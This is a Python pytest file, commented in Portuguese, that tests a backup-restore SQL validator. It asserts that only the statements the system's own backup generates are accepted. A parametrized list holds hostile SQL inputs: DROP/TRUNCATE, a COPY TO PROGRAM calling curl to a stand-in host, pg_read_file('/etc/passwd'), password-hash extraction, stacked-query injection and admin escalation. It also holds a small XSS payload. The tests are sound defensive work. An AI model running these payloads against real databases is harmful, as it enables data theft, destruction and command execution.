"""Restauração de backup: só aceita os comandos que o próprio backup gera."""
import pytest

from conftest import S  # noqa: F401  (carrega o sistema com o banco de teste)
from api.configuracoes import _separar_comandos, validar_backup_sql

TABELAS = {"clientes", "configuracoes", "usuarios"}
SEQUENCIAS = {"clientes_id_seq", "usuarios_id_seq"}

# Igual ao que _gerar_backup escreve
BACKUP = """-- Backup DevSystem PRIME
-- Gerado em: 07/12/2026 23:00:00

SET client_encoding = 'UTF8';
SET standard_conforming_strings = on;


-- clientes
DELETE FROM "clientes";
INSERT INTO "clientes" ("id", "nome", "obs", "ativo", "saldo", "nascimento") VALUES (1, 'Ana D''Ávila', NULL, TRUE, 12.5, '1990-05-01');
INSERT INTO "clientes" ("id", "nome", "obs", "ativo", "saldo", "nascimento") VALUES (2, 'Oficina; Centro', 'linha 1
linha 2 -- não é comentário', FALSE, -3, NULL);

-- configuracoes
DELETE FROM "configuracoes";
INSERT INTO "configuracoes" ("id", "chave", "valor") VALUES (1, 'empresa_nome', '{''a'': 1e-05}');

-- Sequências
SELECT setval('clientes_id_seq', 2, true);
SELECT setval('usuarios_id_seq', 1, true);
"""


def validar(texto):
    return validar_backup_sql(texto, TABELAS, SEQUENCIAS)


def test_backup_do_sistema_e_aceito_inteiro():
    comandos, erro = validar(BACKUP)
    assert erro is None
    assert comandos[0] == "SET client_encoding = 'UTF8'"
    assert 'DELETE FROM "clientes"' in comandos, "o DELETE depois do comentário não pode sumir"
    assert "SELECT setval('clientes_id_seq', 2, true)" in comandos, "nem o primeiro setval"
    assert len(comandos) == 9


def test_textos_com_ponto_e_virgula_aspas_e_quebra_de_linha():
    comandos = _separar_comandos(BACKUP)
    insert2 = next(c for c in comandos if "VALUES (2," in c)
    assert "'Oficina; Centro'" in insert2 and "linha 2 -- não é comentário" in insert2


@pytest.mark.parametrize("ataque", [
    'DROP TABLE "clientes";',
    'DELETE FROM "clientes" WHERE id > 0;',
    "TRUNCATE clientes;",
    "ALTER ROLE postgres PASSWORD 'x';",
    "COPY clientes TO PROGRAM 'curl http://mal.exemplo';",
    "SELECT pg_read_file('/etc/passwd');",
    "CREATE FUNCTION f() RETURNS int AS $$ SELECT 1 $$ LANGUAGE sql;",
    "SET session_replication_role = 'origin';",
    "SET search_path = pg_catalog;",
    'UPDATE "usuarios" SET perfil = \'administrador\';',
    'INSERT INTO "clientes" ("id", "nome") VALUES (3, (SELECT senha_hash FROM usuarios LIMIT 1));',
    'INSERT INTO "clientes" ("id", "nome") VALUES (3, pg_read_file(\'/etc/passwd\'));',
    'INSERT INTO "clientes" ("id", "nome") VALUES (3, E\'\\x41\');',
    'INSERT INTO "clientes" ("id", "nome") VALUES (3, $$x$$);',
    'INSERT INTO "clientes" ("id", "nome") VALUES (3, \'a\') RETURNING *;',
    'INSERT INTO "clientes" ("id", "nome") VALUES (3, \'a\'), (4, \'b\');',
    'INSERT INTO "clientes" ("id", "nome") VALUES (3);',
    'INSERT INTO "clientes" ("id", "nome") VALUES (3, \'a\') ON CONFLICT DO NOTHING;',
    'INSERT INTO "clientes" ("id", "nome") SELECT 1, \'a\';',
    'INSERT INTO "pg_authid" ("rolname") VALUES (\'x\');',
    'INSERT INTO pg_catalog."clientes" ("id") VALUES (1);',
    'INSERT INTO "tabela_que_nao_existe" ("id") VALUES (1);',
    'DELETE FROM "pg_authid";',
    "SELECT setval('outra_seq', 1, true);",
    "SELECT setval('clientes_id_seq', (SELECT 1), true);",
    'INSERT INTO "clientes" ("id", "nome") VALUES (3, \'a\') /* comentário */;',
    'INSERT INTO "clientes" ("id", "nome") VALUES (3, \'a\'); DROP TABLE "clientes"; --\');',
    "BEGIN; COMMIT;",
])
def test_comando_estranho_recusa_o_arquivo_inteiro(ataque):
    comandos, erro = validar(BACKUP + "\n" + ataque + "\n")
    assert comandos is None and erro.startswith("Arquivo recusado")


def test_injecao_dentro_de_texto_continua_texto():
    """Um ';' ou '--' dentro de um texto bem fechado é só texto, não comando."""
    ok = 'INSERT INTO "clientes" ("id", "nome") VALUES (3, \'x\'\'); DROP TABLE clientes; --\');'
    comandos, erro = validar(ok)
    assert erro is None and len(comandos) == 1


def test_arquivo_vazio_ou_de_outro_tipo():
    assert validar("")[0] is None
    assert validar("-- só comentário\n")[0] is None
    assert validar("PK\x03\x04 lixo de um arquivo zip")[0] is None


def test_mensagem_de_recusa_nao_leva_html():
    _, erro = validar('<img src=x onerror=alert(1)>;')
    assert "<" not in erro and ">" not in erro


def test_rotas_exigem_administrador():
    c = S.app.test_client()
    assert c.post("/api/backup/restaurar-upload").status_code == 401
    with c.session_transaction() as s:
        s["user_id"], s["perfil"], s["nome"] = 999, "mecanico", "Mecânico"
    assert c.post("/api/backup/restaurar-upload").status_code == 403
    assert c.post("/api/backup/restaurar/backup_20260101_000000.sql").status_code == 403
